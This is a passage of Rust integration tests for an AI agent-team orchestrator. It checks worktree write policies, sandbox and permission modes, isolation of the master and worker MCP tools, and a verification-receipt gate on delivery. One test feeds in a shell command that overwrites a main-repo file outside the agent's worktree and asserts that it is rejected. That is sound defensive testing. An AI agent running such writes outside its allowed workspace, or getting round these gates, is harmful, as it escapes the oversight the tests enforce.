    let wt_task = fx.create_committed_worktree_task("Isolated write test", "wt.txt", "ok\n");
    let wt_policy = WorkspaceWritePolicy::for_task(&wt_task, Some(&project), &all_projects);
    assert!(!wt_policy.is_read_only_locked());
    assert!(!wt_policy.enforce_cli_sandbox);
    assert!(!PermissionPolicy::agy_acp_allows_skip_permissions(
        PermissionMode::Turbo,
        &wt_policy
    ));
    assert_eq!(
        PermissionPolicy::claude_interactive_permission_mode_for_policy(
            PermissionMode::Turbo,
            &wt_policy
        ),
        "auto"
    );
    assert!(wt_policy
        .check_file_write(
            Some(&json!({ "file_path": Path::new(&wt_task.workdir).join("wt.txt") })),
            None
        )
        .is_ok());
    assert!(wt_policy
        .check_file_write(Some(&json!({ "file_path": fx.repo_dir.join("base.txt") })), None)
        .is_err());
    assert!(wt_policy
        .check_shell_command(&format!("echo hacked > {}/base.txt", main_repo_str))
        .is_err());
}

#[tokio::test]
async fn test_restore_team_preserves_verification_receipt_and_mcp_plane_isolation() {
    let mut fx = WorktreeDeliveryFixture::new(
        "restore-team-inv",
        Some("test -f restored_ok.txt"),
        DeliveryPolicy::LocalMergeAndCleanup,
    )
    .await;

    let now = Utc::now().timestamp_millis();
    fx.harness
        .db
        .insert_team(&agent_teams_core::models::Team {
            id: "team-inv-restore".into(),
            title: "Restore Invariant Team".into(),
            goal: "Verify restore safety".into(),
            status: "completed".into(),
            max_handoff_rounds: 6,
            handoff_rounds_used: 2,
            conclusion_markdown: String::new(),
            conclusion_source: agent_teams_core::models::TeamConclusionSource::None,
            conclusion_author: String::new(),
            conclusion_updated_at: None,
            created_at: now,
            updated_at: now,
        })
        .unwrap();

    let mut coder = fx.create_committed_worktree_task("Team coder", "restored_ok.txt", "ok\n");
    coder.team_id = Some("team-inv-restore".into());
    coder.member_name = "coder".into();
    fx.harness.db.delete_task(&coder.id).unwrap();
    fx.harness.db.insert_task(&coder).unwrap();

    // Disband team (dirty/unmerged worktree is strictly preserved on disk)
    fx.harness.orch.disband_team("team-inv-restore").unwrap();
    assert_eq!(
        fx.harness
            .db
            .get_team("team-inv-restore")
            .unwrap()
            .unwrap()
            .status,
        "disbanded"
    );

    // 1. Worker Team MCP MUST NOT expose or permit `restore_team` (plane isolation)
    let team_url = fx
        .harness
        .orch
        .team_mcp_url_for_task("team-inv-restore", &coder.id)
        .expect("derive team MCP URL");
    let team_path = team_url
        .split_once(&format!("http://127.0.0.1:{}", fx.harness.port))
        .map(|(_, path)| path)
        .expect("extract team MCP path");
    let (worker_list_status, worker_list_resp) = fx
        .harness
        .post_json(
            team_path,
            None,
            &json!({
                "jsonrpc": "2.0",
                "id": 10,
                "method": "tools/list",
                "params": {}
            }),
        )
        .await;
    assert_eq!(worker_list_status, 200);
    let worker_tool_names: Vec<&str> = worker_list_resp["result"]["tools"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|t| t["name"].as_str())
        .collect();
    assert!(!worker_tool_names.contains(&"restore_team"));

    let (worker_call_status, worker_call_resp) = fx
        .harness
        .post_json(
            team_path,
            None,
            &json!({
                "jsonrpc": "2.0",
                "id": 11,
                "method": "tools/call",
                "params": {
                    "name": "restore_team",
                    "arguments": { "team_id": "team-inv-restore" }
                }
            }),
        )
        .await;
    assert_eq!(worker_call_status, 200);
    assert!(worker_call_resp["result"]["isError"].as_bool().unwrap_or(false));

    // 2. Master MCP rejects control-plane fields on `restore_team` atomically
    let (is_err_cp, _) = fx
        .harness
        .master_call_tool(
            "restore_team",
            json!({ "team_id": "team-inv-restore", "mode": "turbo" }),
        )
        .await;
    assert!(
        is_err_cp,
        "restore_team carrying forbidden control-plane field must be rejected atomically"
    );
    assert_eq!(
        fx.harness
            .db
            .get_team("team-inv-restore")
            .unwrap()
            .unwrap()
            .status,
        "disbanded"
    );

    // 3. Clean Master MCP `restore_team` restores the team & member, while VerificationReceipt
    //    invariant STILL refuses delivery until deterministic verification passes!
    let (is_err_ok, body) = fx
        .harness
        .master_call_tool("restore_team", json!({ "team_id": "team-inv-restore" }))
        .await;
    assert!(!is_err_ok, "clean Master MCP restore_team must succeed: {}", body);
    let parsed: Value = serde_json::from_str(&body).unwrap();
    assert_eq!(parsed["restored"], json!(true));
    assert_eq!(parsed["status"], json!("completed"));

    // Delivery without fresh receipt MUST STILL BE REJECTED after restore
    assert!(
        fx.harness
            .orch
            .deliver_task(&coder.id, DeliveryAction::MergeAndCleanup, true)
            .await
            .is_err(),
        "restoring a team must NEVER bypass VerificationReceipt gate"
    );

    // Running verification + deliver succeeds cleanly
    let receipt = fx
        .harness
        .orch
        .run_task_verification(&coder.id)
        .await
        .unwrap();
    assert!(receipt.passed);
    let delivered = fx
        .harness
        .orch
        .deliver_task(&coder.id, DeliveryAction::MergeAndCleanup, true)
        .await
        .unwrap();
    assert!(delivered.merged && delivered.cleaned_up && delivered.team_disbanded);
}

#[tokio::test]
async fn test_shared_member_diff_resolution_and_cross_repo_read_only_mount_invariants() {
    let mut fx_a = WorktreeDeliveryFixture::new(
        "cross-repo-a",
        Some("true"),
        DeliveryPolicy::KeepWorktreeForReview,
    )
    .await;

    // Seed a second independent git repo in the same harness for cross-repo team validation
    let repo_b_dir = fx_a.harness.root_dir.join("repo-b");
    std::fs::create_dir_all(&repo_b_dir).unwrap();
    run_git(&repo_b_dir, &["init", "-b", "main"]);
    run_git(&repo_b_dir, &["config", "user.email", "invariants@local"]);
    run_git(&repo_b_dir, &["config", "user.name", "Invariants Test"]);
    std::fs::write(repo_b_dir.join("api.txt"), "v1\n").unwrap();
    run_git(&repo_b_dir, &["add", "-A"]);
    run_git(&repo_b_dir, &["commit", "-m", "init repo-b"]);

    let now = Utc::now().timestamp_millis();
    let project_b_id = format!("proj-inv-b-{}", Uuid::new_v4());
    fx_a.harness
        .db
        .upsert_project(&Project {
            id: project_b_id.clone(),
            name: "repo-b".into(),
            path: repo_b_dir.to_string_lossy().to_string(),
            description: "second repo".into(),
            default_mode: "auto".into(),
            init_script: None,
            default_instructions: String::new(),
            kind: "user".into(),
            verify_command: Some("true".into()),
            delivery_policy: DeliveryPolicy::KeepWorktreeForReview,
            autonomy_override: None,
            created_at: now,
        })
        .unwrap();

    // 1. Create a cross-repo team via Master MCP with 2 writers + 1 read-only reviewer mounting both
    let (is_err, body) = fx_a
        .harness
        .master_call_tool(
            "create_team",
            json!({
                "title": "跨仓写审验证小队",
                "goal": "前后端联调并跨仓只读审查",
                "members": [
                    {
                        "member_name": "fe-dev",
                        "project": fx_a.project_id,
                        "prompt": "实现前端",
                        "isolation": "worktree",
                        "start_immediately": false
                    },
                    {
                        "member_name": "be-dev",
                        "project": project_b_id,
                        "prompt": "实现后端",
                        "isolation": "worktree",
                        "start_immediately": false
                    },
                    {
                        "member_name": "reviewer",
                        "prompt": "只读跨仓审查",
                        "access_mode": "read_only",
                        "mount_members": ["fe-dev", "be-dev"],
                        "start_immediately": false
                    }
                ]
            }),
        )
        .await;
    assert!(!is_err, "cross-repo create_team with read_only mount_members must succeed: {}", body);
    let parsed: Value = serde_json::from_str(&body).unwrap();
    let team_id = parsed["team_id"].as_str().unwrap().to_string();
    let detail = fx_a.harness.orch.get_team_detail(&team_id).unwrap();
    let fe_task = detail.members.iter().find(|m| m.member_name == "fe-dev").unwrap();
    let be_task = detail.members.iter().find(|m| m.member_name == "be-dev").unwrap();
    let rev_task = detail.members.iter().find(|m| m.member_name == "reviewer").unwrap();

    // Reviewer MUST NOT create a disposable worktree, MUST be ReadOnlyLocked, and MUST mount both devs
    assert_eq!(rev_task.isolation_type, "direct");
    assert_eq!(
        rev_task.access_mode,
        agent_teams_core::models::WorkspaceAccessMode::ReadOnly
    );
    assert_eq!(rev_task.mounted_task_ids, vec![fe_task.id.clone(), be_task.id.clone()]);
    assert!(!rev_task.tracks_code_diff());
    let rev_policy = agent_teams_core::worker::permission::WorkspaceWritePolicy::for_task(
        rev_task,
        None,
        &fx_a.harness.db.list_projects().unwrap(),
    );
    assert!(rev_policy.is_read_only_locked());
    assert!(rev_policy.enforce_cli_sandbox);

    // Team deliverables MUST group into 2 concrete repos with @reviewer attached as mounted_ro on both
    let deliverables = fx_a.harness.orch.get_team_workspaces(&team_id).unwrap();
    assert_eq!(deliverables.len(), 2);
    assert_eq!(deliverables[0].owner_task_id, fe_task.id);
    assert_eq!(deliverables[1].owner_task_id, be_task.id);
    for d in &deliverables {
        assert!(d.participants.iter().any(|p| p.task_id == rev_task.id
            && p.access == agent_teams_core::models::WorkspaceParticipantAccess::MountedRo));
    }

    // 2. Verify shared team member `get_task_diff` transparently resolves owner's committed diff
    let owner = fx_a.create_committed_worktree_task("Owner feat", "feature.txt", "hello world\n");
    fx_a.harness
        .db
        .insert_team(&agent_teams_core::models::Team {
            id: "team-shared-diff".into(),
            title: "单仓写审".into(),
            goal: "diff透传".into(),
            status: "active".into(),
            max_handoff_rounds: 4,
            handoff_rounds_used: 0,
            conclusion_markdown: String::new(),
            conclusion_source: agent_teams_core::models::TeamConclusionSource::None,
            conclusion_author: String::new(),
            conclusion_updated_at: None,
            created_at: now,
            updated_at: now,
        })
        .unwrap();
    // Attach owner + shared reviewer to the same workdir
    let mut owner_in_team = owner.clone();
    owner_in_team.id = "t-shared-owner".into();
    owner_in_team.team_id = Some("team-shared-diff".into());
    owner_in_team.member_name = "coder".into();
    fx_a.harness.db.insert_task(&owner_in_team).unwrap();

    let mut shared_rev = owner_in_team.clone();
    shared_rev.id = "t-shared-rev".into();
    shared_rev.member_name = "reviewer".into();
    shared_rev.isolation_type = "shared".into();
    shared_rev.access_mode = agent_teams_core::models::WorkspaceAccessMode::ReadOnly;
    shared_rev.diff_files_count = 0;
    shared_rev.diff_additions = 0;
    shared_rev.diff_deletions = 0;
    fx_a.harness.db.insert_task(&shared_rev).unwrap();

    assert!(!shared_rev.tracks_code_diff());
    let rev_diff = fx_a.harness.orch.get_task_diff(&shared_rev.id).unwrap();
    assert_eq!(rev_diff.files.len(), 1);
    assert_eq!(rev_diff.files[0].path, "feature.txt");
    assert_eq!(rev_diff.branch, owner_in_team.branch_name.unwrap_or_default());
}
